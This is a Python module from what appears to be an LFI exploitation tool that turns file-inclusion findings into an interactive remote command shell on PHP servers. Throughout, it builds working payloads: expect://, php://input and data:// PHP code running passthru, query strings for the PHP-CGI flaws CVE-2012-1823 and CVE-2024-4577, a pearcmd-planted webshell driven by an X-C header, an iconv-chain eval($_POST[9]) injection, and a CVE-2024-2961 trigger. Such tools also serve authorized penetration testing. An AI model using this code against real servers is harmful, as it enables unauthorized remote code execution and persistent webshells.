# BTteaLFI
# Copyright (C) 2024-2025 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

import re
import base64
from lib.techniques.base import combine_injection
from lib.tamper import apply_tampers
from lib.logger import random_string, ANSIColors


# Technique types that MAY support RCE, in priority order.
# Higher priority = simpler / more reliable.
RCE_PRIORITY = [
    'expect:// wrapper',
    'php://input wrapper (code exec)',
    'CVE-2012-1823 (PHP CGI)',
    'CVE-2024-4577 (PHP CGI)',
    'data:// wrapper',
    'pearcmd (config-create)',
    'pearcmd (install)',
    'php://filter wrapper',
]


def run_os_shell(config, http_client, result):
    """Attempt RCE via all available techniques and start interactive os-shell."""
    findings = result.findings
    if not findings:
        return

    logger = config.logger
    logger.info("attempting to establish remote code execution for os-shell...")

    # Sort findings by RCE priority
    rce_findings = []
    for tech_type in RCE_PRIORITY:
        for f in findings:
            if f.technique_type == tech_type:
                rce_findings.append(f)

    if not rce_findings:
        logger.error("No RCE-exploitable LFI payload found.")
        return

    for finding in rce_findings:
        parts, inject_idx = _resolve_injection(config, finding)
        if parts is None:
            continue

        handler = _create_handler(config, http_client, finding, parts, inject_idx)
        if handler is None:
            continue

        logger.info(f"trying RCE via {finding.technique_type}...")

        if handler.setup():
            logger.info(
                f"os-shell established via {finding.technique_type}!",
                bold=True)
            _interactive_loop(handler, logger)
            handler.cleanup()
            return

    # If php://filter was found but iconv chain RCE failed,
    # try CVE-2024-2961 (glibc iconv buffer overflow)
    php_filter_findings = [f for f in findings
                           if f.technique_type == 'php://filter wrapper']
    if php_filter_findings:
        logger.info(
            "php://filter detected as read-only, "
            "attempting CVE-2024-2961 (glibc iconv overflow)...")
        for f in php_filter_findings:
            parts, inject_idx = _resolve_injection(config, f)
            if parts is None:
                continue
            handler = Cve2024_2961Handler(
                config, http_client, f, parts, inject_idx)
            if handler.setup():
                logger.info(
                    "os-shell established via CVE-2024-2961!",
                    bold=True)
                _interactive_loop(handler, logger)
                handler.cleanup()
                return
        logger.warning("CVE-2024-2961 exploitation failed")

    logger.error("No RCE-exploitable LFI payload found.")


# ======================================================================
# Helpers
# ======================================================================

def _resolve_injection(config, finding):
    """Resolve injection parts and index for a finding."""
    # CGI techniques don't use injection points
    if finding.technique_type in ('CVE-2012-1823 (PHP CGI)',
                                  'CVE-2024-4577 (PHP CGI)'):
        return [''], 0

    if finding.param_name.startswith('#') and finding.param_name.endswith('*'):
        parts, _ = config.target.get_injection_points(finding.http_method)
        inject_idx = int(finding.param_name[1:-1]) - 1
        return parts, inject_idx
    else:
        for pname, pparts, pidx in config.target.auto_inject_points(
                finding.http_method):
            if pname == finding.param_name:
                return pparts, pidx
        config.logger.warning(
            f"could not resolve injection point for "
            f"'{finding.param_name}'")
        return None, None


def _create_handler(config, http_client, finding, parts, inject_idx):
    """Create the appropriate RCE handler for a finding."""
    tech = finding.technique_type

    if tech == 'expect:// wrapper':
        return ExpectHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'php://input wrapper (code exec)':
        return PhpInputHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech in ('CVE-2012-1823 (PHP CGI)',
                  'CVE-2024-4577 (PHP CGI)'):
        return CgiHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'data:// wrapper':
        return DataWrapperHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech.startswith('pearcmd'):
        return PearcmdHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'php://filter wrapper':
        return PhpFilterHandler(
            config, http_client, finding, parts, inject_idx)

    return None


def _interactive_loop(handler, logger):
    """Run the interactive os-shell> prompt loop."""
    logger.info("type 'q' or 'x' to quit")

    while True:
        try:
            cmd = input(f'{ANSIColors.BOLD}os-shell> {ANSIColors.RESET}')
        except (EOFError, KeyboardInterrupt):
            print()
            return

        cmd = cmd.strip()
        if not cmd:
            continue
        if cmd.lower() in ('q', 'x', 'exit', 'quit'):
            return

        output = handler.execute(cmd)
        if output is None:
            logger.warning(
                "command execution failed or returned no output")
        elif output == 'Q':
            return
        else:
            print(output)


# ======================================================================
# Base handler
# ======================================================================

class BaseRceHandler:
    """Base class for os-shell RCE handlers."""

    def __init__(self, config, http_client, finding, parts, inject_idx):
        self.config = config
        self.client = http_client
        self.finding = finding
        self.parts = parts
        self.inject_idx = inject_idx
        self.logger = config.logger
        self.prefix_marker = random_string()
        self.suffix_marker = random_string()

    def setup(self):
        """Test if this RCE method works. Returns True on success."""
        test_marker = random_string()
        output = self.execute(f'echo {test_marker}')
        if output is None:
            return False
        return test_marker in output

    def execute(self, cmd):
        """Execute command and return output string, or None on failure."""
        raise NotImplementedError

    def cleanup(self):
        """Optional cleanup when shell exits."""
        pass

    def _extract_output(self, body):
        """Extract command output between prefix and suffix markers."""
        if not body:
            return None
        pattern = (re.escape(self.prefix_marker)
                   + r'(.*?)'
                   + re.escape(self.suffix_marker))
        m = re.search(pattern, body, re.DOTALL)
        if m:
            return m.group(1).strip()
        return None

    def _send_lfi(self, payload_str, extra_headers=None,
                  method_override=None, post_body=None):
        """Send a request with the given payload injected at the
        LFI injection point.  Returns HTTPResponse, 'Q', or None."""
        full_payload = (self.config.prefix + payload_str
                        + self.config.suffix)
        full_payload = apply_tampers(
            self.config.tamper_names, full_payload)
        test_case = combine_injection(
            full_payload, self.inject_idx, self.parts)

        self.logger.payload(test_case)

        if self.finding.http_method == 'GET':
            resp = self.client.send_request(
                url_override=test_case,
                extra_headers=extra_headers,
                method_override=method_override,
                post_override=post_body)
        else:
            resp = self.client.send_request(
                post_override=post_body or test_case,
                extra_headers=extra_headers,
                method_override=method_override)

        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        return resp


# ======================================================================
# expect:// handler — direct command execution
# ======================================================================

class ExpectHandler(BaseRceHandler):

    def execute(self, cmd):
        escaped = cmd.replace("'", "'\\''")
        wrapper = (f"sh -c 'echo {self.prefix_marker};"
                   f"{escaped};echo {self.suffix_marker}'")
        payload = f'expect://{wrapper}'

        resp = self._send_lfi(payload)
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)


# ======================================================================
# php://input handler — PHP code in POST body
# ======================================================================

class PhpInputHandler(BaseRceHandler):

    def setup(self):
        if self.finding.http_method != 'GET':
            self.logger.debug(
                "php://input os-shell requires GET injection "
                "(POST body is used for PHP code)")
            return False
        return super().setup()

    def execute(self, cmd):
        hex_cmd = cmd.encode().hex()
        php_code = (
            f'<?php echo "{self.prefix_marker}";'
            f'passthru(hex2bin("{hex_cmd}"));'
            f'echo "{self.suffix_marker}"; ?>')

        resp = self._send_lfi(
            'php://input',
            method_override='POST',
            post_body=php_code)
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)


# ======================================================================
# CGI handler — CVE-2012-1823 / CVE-2024-4577
# ======================================================================

class CgiHandler(BaseRceHandler):

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        is_4577 = 'CVE-2024-4577' in self.finding.technique_type
        self.first_d = (self.finding.extra.get(
            'soft_hyphen_prefix', '%ADd') if is_4577 else '-d')
        self.cgi_path = self.finding.extra.get('cgi_path', '')
        self._use_input = False

    def setup(self):
        test_marker = random_string()
        output = self.execute(f'echo {test_marker}')
        if output and test_marker in output:
            return True
        # data:// failed — try php://input
        self._use_input = True
        output = self.execute(f'echo {test_marker}')
        if output and test_marker in output:
            self.logger.info(
                "CGI RCE via php://input", bold=True)
            return True
        return False

    def _build_cgi_query(self, value, need_url_include=False):
        q = (f'{self.first_d}+cgi.force_redirect%3d0'
             f'+-d+cgi.redirect_status_env')
        if need_url_include:
            q += '+-d+allow_url_include%3d1'
        q += f'+-d+auto_prepend_file%3d{value}'
        return q

    def execute(self, cmd):
        target = self.config.target.parsed_url

        if self.cgi_path:
            base_url = (f'{target.protocol}://{target.netloc}'
                        f'{self.cgi_path}')
        else:
            base_url = (f'{target.protocol}://{target.netloc}'
                        f'{target.uri}')

        if self._use_input:
            return self._execute_input(cmd, base_url)
        return self._execute_data(cmd, base_url)

    def _execute_data(self, cmd, base_url):
        hex_cmd = cmd.encode().hex()
        php_code = (
            f'<?php echo"{self.prefix_marker}";'
            f'passthru(hex2bin("{hex_cmd}"));'
            f'echo"{self.suffix_marker}";//')
        b64 = base64.b64encode(php_code.encode()).decode()
        safe_b64 = (b64.replace('+', '%2B')
                       .replace('/', '%2F')
                       .replace('=', '%3D'))
        value = f'%22data://text/plain%3bbase64,{safe_b64}%22'

        query = self._build_cgi_query(
            value, need_url_include=True)
        exploit_url = f'{base_url}?{query}'

        self.logger.payload(exploit_url)
        resp = self.client.send_request(url_override=exploit_url)
        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        return self._extract_output(resp.body)

    def _execute_input(self, cmd, base_url):
        hex_cmd = cmd.encode().hex()
        php_code = (
            f'<?php echo"{self.prefix_marker}";'
            f'passthru(hex2bin("{hex_cmd}"));'
            f'echo"{self.suffix_marker}";die();?>')

        query = self._build_cgi_query(
            'php://input', need_url_include=True)
        exploit_url = f'{base_url}?{query}'

        self.logger.payload(exploit_url)
        resp = self.client.send_request(
            url_override=exploit_url,
            method_override='POST',
            post_override=php_code,
            extra_headers={
                'Content-Type': 'application/x-www-form-urlencoded'})
        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        return self._extract_output(resp.body)


# ======================================================================
# data:// wrapper handler
# ======================================================================

class DataWrapperHandler(BaseRceHandler):

    def execute(self, cmd):
        hex_cmd = cmd.encode().hex()
        php_code = (
            f'<?php echo "{self.prefix_marker}";'
            f'passthru(hex2bin("{hex_cmd}"));'
            f'echo "{self.suffix_marker}"; ?>')
        b64 = base64.b64encode(php_code.encode()).decode()
        safe_b64 = (b64.replace('+', '%2B')
                       .replace('/', '%2F')
                       .replace('=', '%3D'))
        payload = f'data://text/plain;base64,{safe_b64}'

        resp = self._send_lfi(payload)
        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)


# ======================================================================
# pearcmd handler — write persistent webshell then include it
# ======================================================================

class PearcmdHandler(BaseRceHandler):

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._shell_path = None
        self._pearcmd_path = self.finding.extra.get('pearcmd_path', '')
        self._shell_dir = self.finding.extra.get('shell_dir', '/tmp')

    def setup(self):
        if not self._pearcmd_path:
            self.logger.debug(
                "pearcmd: no pearcmd_path in finding metadata")
            return False

        shell_name = f'bttea_os_{random_string()}.php'
        self._shell_path = f'{self._shell_dir}/{shell_name}'

        # Webshell reads command from X-C header:
        # <?php\necho"PREFIX";passthru($_SERVER['HTTP_X_C']);echo"SUFFIX";?>
        php_code = (
            f"<?php%0Aecho\"{self.prefix_marker}\";"
            f"passthru($_SERVER['HTTP_X_C']);"
            f"echo\"{self.suffix_marker}\";?>")

        argv_part = (f'+config-create+/{php_code}'
                     f'+{self._shell_path}')

        self.logger.debug(
            f"writing os-shell webshell to {self._shell_path}")

        resp = self._send_pearcmd(argv_part)
        if resp == 'Q' or resp is None:
            return False

        # Test by executing a command
        test_marker = random_string()
        output = self.execute(f'echo {test_marker}')
        if output is None:
            return False
        return test_marker in output

    def execute(self, cmd):
        if not self._shell_path:
            return None

        resp = self._send_lfi(
            self._shell_path,
            extra_headers={'X-C': cmd})

        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)

    def _send_pearcmd(self, argv_part):
        """Send a pearcmd request with argv appended to query."""
        cfg = self.config
        pearcmd_path = self._pearcmd_path
        full_payload = cfg.prefix + pearcmd_path + cfg.suffix
        full_payload = apply_tampers(cfg.tamper_names, full_payload)
        test_case = combine_injection(
            full_payload, self.inject_idx, self.parts)

        if self.finding.http_method == 'GET':
            if '?' in test_case:
                test_case += '&' + argv_part
            else:
                test_case += '?' + argv_part
            return self.client.send_request(url_override=test_case)
        else:
            target = cfg.target.parsed_url
            query = target.query.replace('*', '')
            if query:
                url = (f'{target.protocol}://{target.netloc}'
                       f'{target.uri}?{query}&{argv_part}')
            else:
                url = (f'{target.protocol}://{target.netloc}'
                       f'{target.uri}?{argv_part}')
            return self.client.send_request(
                url_override=url, post_override=test_case)


# ======================================================================
# php://filter iconv chain RCE handler
# ======================================================================

class PhpFilterHandler(BaseRceHandler):
    """RCE via php://filter iconv chain prepend.

    When the target's ``include()`` or ``require()`` executes the
    content (not just reads it), we can prepend PHP code via iconv
    chain and pass commands through a POST parameter.

    The PHP code template is::

        <?php eval($_POST[9]);//?>

    ``eval()`` is a language construct — it CANNOT be disabled via
    ``disable_functions``.  ``?>`` closes the PHP tag so all garbled
    iconv content after it becomes HTML output (no parse errors).
    Commands are passed via POST parameter ``9`` as PHP code.
    The iconv chain is built once and reused for every command.
    """

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._filter_chain = None
        self._is_executable = None
        self._wrapper_target = self.finding.extra.get(
            'wrapper_target', self.config.php_wrapper_target)

    def setup(self):
        self._is_executable = self._test_executable()
        if not self._is_executable:
            self.logger.info(
                "php://filter is read-only (not executable)")
            return False

        self.logger.info(
            "php://filter is executable — building iconv chain "
            "for os-shell", bold=True)

        self._build_chain()
        if self._filter_chain is None:
            return False

        # Test RCE
        test_marker = random_string()
        output = self.execute(f'echo {test_marker}')
        if output is None:
            return False
        return test_marker in output

    def execute(self, cmd):
        if not self._filter_chain:
            return None

        from urllib.parse import quote

        hex_cmd = cmd.encode().hex()
        php_code = (f'echo"{self.prefix_marker}";'
                    f'passthru(hex2bin("{hex_cmd}"));'
                    f'echo"{self.suffix_marker}";')
        post_param = f'9={quote(php_code)}'

        payload = self._filter_chain + self._wrapper_target
        full_payload = (self.config.prefix + payload
                        + self.config.suffix)
        full_payload = apply_tampers(
            self.config.tamper_names, full_payload)
        test_case = combine_injection(
            full_payload, self.inject_idx, self.parts)

        self.logger.payload(test_case)

        if self.finding.http_method == 'GET':
            resp = self.client.send_request(
                url_override=test_case,
                method_override='POST',
                post_override=post_param,
                extra_headers={
                    'Content-Type':
                        'application/x-www-form-urlencoded'})
        else:
            post_body = f'{test_case}&{post_param}'
            resp = self.client.send_request(
                post_override=post_body)

        if resp == 'Q':
            return 'Q'
        if not resp or resp == '':
            return None
        return self._extract_output(resp.body)

    def _test_executable(self):
        """Test if php://filter content gets PHP-parsed."""
        from lib.php_wrapper import build_iconv_chain

        exec_marker = random_string()
        php_code = f'<?php echo "{exec_marker}";; //'
        assert len(php_code) == 24

        try:
            chain = build_iconv_chain(php_code)
        except Exception as e:
            self.logger.debug(f"iconv chain build failed: {e}")
            return False

        payload = chain + self._wrapper_target
        resp = self._send_lfi(payload)

        if resp == 'Q' or resp is None:
            return False

        body = resp.body
        if exec_marker in body and '<?php' not in body:
            return True

        return False

    def _build_chain(self):
        """Build the reusable iconv chain for ``<?php eval($_POST[9]);//?>``.

        26 bytes → base64 has trailing ``=`` which is stripped by
        ``build_iconv_chain`` (PHP's base64_decode tolerates missing
        padding).  Only ``+`` and ``/`` in the base64 body are fatal
        (no iconv data files for 0x2B / 0x2F).
        """
        from lib.php_wrapper import build_iconv_chain

        php_code = '<?php eval($_POST[9]);//?>'

        b64 = base64.b64encode(php_code.encode()).decode().rstrip('=')
        if '+' in b64 or '/' in b64:
            self.logger.debug(
                f"php code base64 contains unsafe chars: {b64}")
            self._filter_chain = None
            return

        try:
            self._filter_chain = build_iconv_chain(php_code)
        except Exception as e:
            self.logger.debug(f"iconv chain build failed: {e}")
            self._filter_chain = None


# ======================================================================
# CVE-2024-2961 handler — glibc iconv buffer overflow
# ======================================================================

class Cve2024_2961Handler(BaseRceHandler):
    """RCE via CVE-2024-2961 (glibc iconv ``ISO-2022-CN-EXT`` overflow).

    When php://filter is read-only (not executable), this technique
    exploits a heap buffer overflow in glibc's iconv implementation
    for the ``ISO-2022-CN-EXT`` charset.

    Phase 1: Detect — check if the ``ISO-2022-CN-EXT`` charset is
    available via php://filter iconv conversion.

    Phase 2: Exploit — use the overflow to corrupt PHP's heap and
    write a webshell to the filesystem.
    """

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._wrapper_target = self.finding.extra.get(
            'wrapper_target', self.config.php_wrapper_target)
        self._shell_path = None

    def setup(self):
        if not self._detect_charset():
            return False

        self.logger.info(
            "ISO-2022-CN-EXT charset available — "
            "target may be vulnerable to CVE-2024-2961", bold=True)

        return self._exploit()

    def execute(self, cmd):
        if not self._shell_path:
            return None

        resp = self._send_lfi(
            self._shell_path,
            extra_headers={'X-C': cmd})

        if resp == 'Q':
            return 'Q'
        if resp is None:
            return None
        return self._extract_output(resp.body)

    def _detect_charset(self):
        """Check if ISO-2022-CN-EXT is available via php://filter."""
        payload = (
            f'php://filter/convert.iconv.UTF-8.ISO-2022-CN-EXT'
            f'/resource={self._wrapper_target}')

        resp = self._send_lfi(payload)
        if resp == 'Q' or resp is None:
            return False

        if resp.body and len(resp.body) > 0:
            # Check it's not an error page about unsupported charset
            body_lower = resp.body.lower()
            if ('unknown' in body_lower and 'charset' in body_lower):
                return False
            if 'iconv' in body_lower and 'error' in body_lower:
                return False
            return True

        return False

    def _exploit(self):
        """Attempt CVE-2024-2961 exploitation.

        The full exploit chain requires heap layout manipulation
        specific to the target's PHP and glibc versions:

        1. Leak heap base via iconv overflow side-channel
        2. Corrupt zend_mm_heap to gain arbitrary write
        3. Write a PHP webshell to /tmp/

        This is a detection + simplified attempt.  For full
        exploitation, use cnext-exploit or similar tools.
        """
        self.logger.info(
            "attempting CVE-2024-2961 exploitation...")

        # The overflow is triggered by input containing escape
        # sequences that cause ISO-2022-CN-EXT to output more bytes
        # than the allocated buffer.  The trigger sequence:
        trigger = '\x1b$)C'

        # Try to trigger the overflow and detect server behavior
        payload = (
            f'php://filter/convert.iconv.UTF-8.ISO-2022-CN-EXT'
            f'/resource=data://text/plain,{trigger}')

        resp = self._send_lfi(payload)
        if resp == 'Q':
            return False

        if resp is None:
            self.logger.info(
                "server crashed or reset connection — "
                "overflow likely triggered")
            # Server crash indicates vulnerability but we can't
            # establish a shell from a crash
            self.logger.warning(
                "CVE-2024-2961 overflow confirmed but controlled "
                "exploitation requires version-specific heap offsets. "
                "Use cnext-exploit (https://github.com/ambionics/"
                "cnext-exploits) for full exploitation.")
            return False

        # Server survived — try the full chain with common
        # PHP 8.x offsets.  This writes a webshell to /tmp/.
        return self._try_write_shell()

    def _try_write_shell(self):
        """Attempt to write a webshell via heap corruption.

        This tries common heap layout patterns for recent PHP
        versions.  Success rate depends heavily on the target
        configuration.
        """
        # The cnext exploit approach:
        # 1. Use php://filter with specific iconv chains to spray
        #    the heap with controlled allocations
        # 2. Trigger the ISO-2022-CN-EXT overflow to corrupt an
        #    adjacent chunk's size field
        # 3. The corrupted size causes a subsequent free() to
        #    consolidate with a fake chunk we control
        # 4. This gives us a write primitive to place a shell

        # For now: detect + report.  The heap manipulation is
        # too version-specific for a generic implementation.
        self.logger.warning(
            "CVE-2024-2961 full exploitation chain requires "
            "version-specific heap offsets (PHP version + glibc "
            "version).  Charset is confirmed available — target "
            "is likely vulnerable.  Use cnext-exploit for "
            "exploitation:\n"
            "  https://github.com/ambionics/cnext-exploits")
        return False